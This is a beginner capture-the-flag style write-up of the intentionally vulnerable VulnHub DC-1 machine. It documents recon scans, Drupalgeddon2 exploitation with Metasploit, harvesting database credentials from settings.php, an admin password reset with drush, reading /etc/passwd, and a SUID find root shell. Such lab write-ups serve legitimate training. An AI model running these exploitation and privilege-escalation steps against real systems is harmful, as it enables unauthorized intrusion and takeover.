# DC-1 (VulnHub) — Q&A-Based Penetration Testing Report

![Platform](https://img.shields.io/badge/platform-VulnHub-blue)
![Level](https://img.shields.io/badge/level-Beginner-green)
![OS](https://img.shields.io/badge/OS-Linux%20(Debian)-orange)
![Style](https://img.shields.io/badge/methodology-Question--based-purple)
![Status](https://img.shields.io/badge/status-Rooted-success)

**Target Machine:** DC-1
**Operating System:** Linux (Debian-based)
**Level:** Beginner
**Primary Attack Vector:** Drupal 7 — Drupalgeddon2 (Metasploit module)
**Privilege Escalation:** Misconfigured SUID permission on the `find` binary
**Approach:** Answering a fixed set of 7 questions, in order, from reconnaissance through to root

---

## Table of Contents

1. [Summary](#summary)
2. [Environment](#environment)
3. [Reconnaissance and Initial Access](#reconnaissance-and-initial-access)
4. [Q1 — What is the Drupal version?](#q1--what-is-the-drupal-version)
5. [Q2 — What is flag1?](#q2--what-is-flag1)
6. [Q3 — What is flag2?](#q3--what-is-flag2)
7. [Q4 — What is the MySQL username and password?](#q4--what-is-the-mysql-username-and-password)
8. [Q5 — What is flag3?](#q5--what-is-flag3)
9. [Q6 — What is flag4?](#q6--what-is-flag4)
10. [Q7 — What is the final flag.txt?](#q7--what-is-the-final-flagtxt)
11. [Attack Chain — Summary](#attack-chain--summary)
12. [Answers Summary](#answers-summary)
13. [Impact Assessment](#impact-assessment)
14. [Remediation Recommendations](#remediation-recommendations)
15. [Lessons Learned](#lessons-learned)
16. [Disclaimer](#disclaimer)

---

## Summary

DC-1 is a beginner-level VulnHub machine built around a fixed sequence of questions: identifying the CMS version, and then recovering four flags plus a final root flag. This report follows that sequence directly — each section below answers exactly one question, in order, starting from the Drupal version and ending with the root flag content.

Initial access is obtained via the **Metasploit Drupalgeddon2 module**, after which the filesystem, the database, Drupal content, and system users are explored in turn, ultimately abusing the SUID-enabled `find` command to reach root.

> All testing was performed exclusively in an isolated, local lab environment.

> **Note:** The `![...](images/...)` references in this report are placeholders. Create an `images/` folder in your GitHub repository and add your own screenshots under the same file names to activate the images.

---

## Environment

| Component | Value |
|---|---|
| Attacker machine | Kali Linux |
| Target IP | `<TARGET_IP>` (varies by environment) |
| Attacker IP | `<ATTACKER_IP>` |

> Throughout this report, the `<TARGET_IP>` and `<ATTACKER_IP>` placeholders should be replaced with the actual IP addresses from your own lab environment.

---

## Reconnaissance and Initial Access

A short set of go-to commands worth memorizing for the eJPT and for any beginner-level box like DC-1. These cover host discovery, port/service scanning, and basic web enumeration — the same commands used throughout the reconnaissance steps below.

**Host discovery**

```bash
netdiscover
# or
arp-scan -l
```

**Combination scan (Nmap)** — full port range, default scripts, version detection, all output formats:

```bash
nmap -Pn -p- -sC -sV <TARGET_IP> -vvv -oA nmap_full
```

**Basic directory scan (Gobuster)**

```bash
gobuster dir -u http://<TARGET_IP>/ -w /usr/share/wordlists/dirb/common.txt
```

**Basic directory scan (Dirb)**

```bash
dirb http://<TARGET_IP>
```

> These four categories — host discovery, full port scan, and two web directory brute-forcers — cover the first few minutes of almost any eJPT-style box, DC-1 included.

---

```

**Key findings:**

- **22/tcp** — SSH service open
- **80/tcp** — HTTP service, CMS identified in the next section
- **111/tcp** — rpcbind service open (not used directly on this machine)

![Nmap scan results](images/01-nmap-scan.png)
*Screenshot: Open ports on the target*

### Web directory and file scanning

```bash
ffuf -u http://<TARGET_IP>/FUZZ -w /usr/share/wordlists/dirb/common.txt
```

This reveals typical CMS-style directories (`/misc/`, `/modules/`, `/themes/`, `/scripts/`, `/admin/`, `/node/`, `/sites/`), and the large number of "disallow" entries in `robots.txt` further narrows down which CMS is running.

### Initial access via Metasploit

A ready-made Metasploit module targeting a known RCE vulnerability in this CMS is used:

```bash
msfconsole
search drupal
use exploit/unix/webapp/drupal_drupageddon2
show options
set rhosts <TARGET_IP>
exploit
```

Once the module runs, a reverse connection listener is started on the target, and a **Meterpreter** session opens shortly after.

![Metasploit Meterpreter session](images/02-metasploit-session.png)
*Screenshot: Meterpreter session opened via the Drupalgeddon2 module*

### Shell stabilization

```bash
shell
python -c 'import pty; pty.spawn("/bin/bash")'
whoami
# www-data
```

A stable shell is now available as the `www-data` user — the starting point for answering every question below.

---

## Q1 — What is the Drupal version?

Visiting the site in a browser shows the "Welcome to Drupal Site" title, and the page source contains an `http-generator: Drupal 7` tag. Running a CMS-specific fingerprinting tool narrows this down further:

```bash
droopescan scan drupal -u http://<TARGET_IP>
```

This identifies the CMS as Drupal, with the possible release narrowed to the **7.22–7.26** range.

![Drupal version fingerprinting](images/00-drupal-version.png)
*Screenshot: CMS and version identification*

> **Answer (Q1):** **Drupal 7** (narrowed to the 7.22–7.26 range by version fingerprinting).

---

## Q2 — What is flag1?

A simple listing in the web root directory directly reveals the first flag:

```bash
ls -la
cat flag1.txt
```

![flag1.txt output](images/03-flag1.png)
*Screenshot: Contents of flag1.txt*

> **Answer (Q2):**
> ```
> Every good CMS needs a config file - and so do you.
> ```

This hint directs the attacker to look for a **configuration file** — like any CMS, Drupal keeps one holding sensitive information, needed for the next question.

---

## Q3 — What is flag2?

Following the hint from Q2, the Drupal default site configuration directory is visited:

```bash
cd sites/default
cat settings.php
```

The `settings.php` file contains Flag 2 directly in its opening comment block, immediately followed by the database connection details:

```php
/**
 *
 * flag2
 * Brute force and dictionary attacks aren't the
 * only ways to gain access (and you WILL need access).
 * What can you do with these credentials?
 *
 */

$databases = array (
  'default' =>
  array (
    'default' =>
    array (
      'database' => 'drupaldb',
      'username' => 'dbuser',
      'password' => 'R0ck3t',
      'host' => 'localhost',
      ...
```

![settings.php contents](images/04-settings-php.png)
*Screenshot: flag2 and database credentials visible in settings.php*

> **Answer (Q3):**
> ```
> flag2
> Brute force and dictionary attacks aren't the
> only ways to gain access (and you WILL need access).
> What can you do with these credentials?
> ```

This hint points toward using the database credentials found alongside it as a stepping stone, rather than as the end goal — which leads directly into the next question.

---

## Q4 — What is the username and password of the MySQL?

The credentials needed for this question are the same ones just found in `settings.php`.

```bash
mysql -u dbuser -p
# Enter R0ck3t when prompted
```

```sql
show databases;
use drupaldb;
show tables;
```

![MySQL login](images/05-mysql-login.png)
*Screenshot: Logging into MySQL with the recovered credentials*

> **Answer (Q4):**
> - **Username:** `dbuser`
> - **Password:** `R0ck3t`
> - (Database name: `drupaldb`, host: `localhost`)

---

## Q5 — What is flag3?

### Finding where flag3 lives

Drupal page/content titles are typically stored in the `node` table:

```sql
select * from node;
```

This lists the titles of published content on the site, including an entry titled **"flag3"** — meaning it must be read through the Drupal web interface, not the database directly.

![node table query](images/06-mysql-node-table.png)
*Screenshot: The flag3-titled entry visible in the node table*

### Getting into the admin panel

Since the admin password in the `users` table is hashed, Drupal's command-line tool **Drush** is used to reset it directly:

```bash
drush user-password admin --password="admin"
```

Login to the Drupal admin panel is then performed:

```
Username: admin
Password: admin
```

![Drupal admin login](images/07-drupal-admin-login.png)
*Screenshot: Logging into the admin panel with the reset password*

### Reading flag3

The page titled **flag3** is opened from the content list.

![flag3 content](images/08-flag3-content.png)
*Screenshot: Contents of the flag3 page*

> **Answer (Q5):**
> ```
> Special PERMS will help FIND the passwd - but you'll need
> to -exec that command to work out how to get what's in the shadow.
> ```

This hint gives an important clue for later: reaching root will require identifying a binary with **special permissions (SUID)** and using it together with `-exec` — and the wording ("passwd", "shadow") points specifically toward the `find` command.

---

## Q6 — What is flag4?

Following the hint from Q5, system users are inspected:

```bash
cat /etc/passwd
```

At the end of the output, a line pointing to a user/directory named **flag4** — distinct from the standard system accounts — stands out:

```bash
ls -la /home
cd /home/flag4
ls -la
cat flag4.txt
```

![flag4.txt output](images/09-flag4.png)
*Screenshot: Contents of flag4.txt*

> **Answer (Q6):**
> ```
> Can you use this same method to find or access the flag in root?
>
> Probably. But perhaps it's not that easy.  Or maybe it is?
> ```

This phrasing directly points to the final step, again directing the attacker toward root privileges via the `find` command and SUID permissions.

---

## Q7 — What is the final flag.txt?

### Finding the SUID binary

Combining the hints from Q5 and Q6, binaries with the SUID bit set are scanned for:

```bash
find / -type f -user root -perm -u=s 2>/dev/null
```

The scan reveals an unexpectedly SUID-enabled binary: **`/usr/bin/find`**.

![SUID scan](images/10-suid-find.png)
*Screenshot: Discovery of the SUID-enabled /usr/bin/find*

### Exploiting it to reach root

[GTFOBins](https://gtfobins.github.io/gtfobins/find/) confirms how `find` can be abused when it carries the SUID bit. Since `sudo` is not available on this machine, the `-exec` option is used directly:

```bash
find . -exec /bin/sh -p \; -quit
whoami
# root
```

![Root shell](images/11-root-shell.png)
*Screenshot: Root shell after the SUID find exploit*

### Reading the final flag

```bash
ls -la /root
cat /root/thefinalflag.txt
```

![thefinalflag.txt output](images/12-final-flag.png)
*Screenshot: Contents of thefinalflag.txt*

> **Answer (Q7):**
> ```
> Well done!!!!
>
> Hopefully you've enjoyed this and learned some new skills.
>
> You can let me know what you thought of this little journey
> by contacting me via Twitter - @DCAU7
> ```

---

## Attack Chain — Summary

```
Reconnaissance (nmap/ffuf) → Drupal identified
        │
        ▼
Metasploit: Drupalgeddon2 → Meterpreter → www-data shell
        │
        ▼
Q1: Version fingerprinting (droopescan) → Drupal 7 (7.22–7.26)
        │
        ▼
Q2: flag1.txt → points to a configuration file
        │
        ▼
Q3: settings.php → flag2 + MySQL credentials
        │
        ▼
Q4: dbuser / R0ck3t → MySQL access confirmed
        │
        ▼
Q5: `node` table → flag3 found → Drush password reset → flag3 read from panel
        │
        ▼
Q6: /etc/passwd → flag4 directory → flag4.txt
        │
        ▼
Q7: SUID `/usr/bin/find` exploitation → Root shell → thefinalflag.txt
```

---

## Answers Summary

| # | Question | Answer |
|---|---|---|
| Q1 | What is the Drupal version? | **Drupal 7** (narrowed to 7.22–7.26) |
| Q2 | What is flag1? | `Every good CMS needs a config file - and so do you.` |
| Q3 | What is flag2? | `flag2` / `Brute force and dictionary attacks aren't the only ways to gain access (and you WILL need access). What can you do with these credentials?` |
| Q4 | MySQL username and password? | `dbuser` / `R0ck3t` |
| Q5 | What is flag3? | `Special PERMS will help FIND the passwd - but you'll need to -exec that command to work out how to get what's in the shadow.` |
| Q6 | What is flag4? | `Can you use this same method to find or access the flag in root? Probably. But perhaps it's not that easy. Or maybe it is?` |
| Q7 | What is the final flag.txt? | `Well done!!!! Hopefully you've enjoyed this and learned some new skills. You can let me know what you thought of this little journey by contacting me via Twitter - @DCAU7` |

---

## Impact Assessment

- Unauthenticated remote code execution via a known CMS vulnerability (Drupalgeddon2)
- Database credentials stored in plain text in a configuration file
- Risk of account takeover without bypassing authentication, via CLI tools such as Drush
- The system user list (`/etc/passwd`) revealing sensitive directory information
- Full system compromise via local privilege escalation

## Remediation Recommendations

- Keep Drupal core and modules up to date, and patch known RCE vulnerabilities (the Drupalgeddon family)
- Store database credentials using environment variables or a secrets manager rather than plain-text files
- Restrict access to administration tools such as `drush` to authorized system administrators only
- Remove unnecessary SUID permissions and audit regularly (`find / -perm -4000`)
- Avoid leaving sensitive directory/file names (e.g. user directories) in a predictable form
- Use a web application firewall (WAF) and perform regular security scanning

## Lessons Learned

- Structuring a report around a fixed question list, rather than around the flags themselves, keeps the final answers easy to verify at a glance.
- Each flag/question in this machine carries an explicit hint toward the next one; reading hints carefully saves time.
- Database access alone may not be enough; when a password is hashed, CMS-specific tools such as `drush` come into play.
- Misconfigured SUID permissions remain a consistent and reliable privilege escalation vector, regardless of how the initial shell was obtained.
- Methodology: **Reconnaissance → Exploitation → Stabilization → Question-by-Question Enumeration → Privilege Escalation**

---

## Disclaimer

This document is intended for educational and portfolio purposes only. The techniques described were applied exclusively against a local, intentionally vulnerable lab machine (VulnHub — DC-1). The methods described here must not be used against systems without authorization.
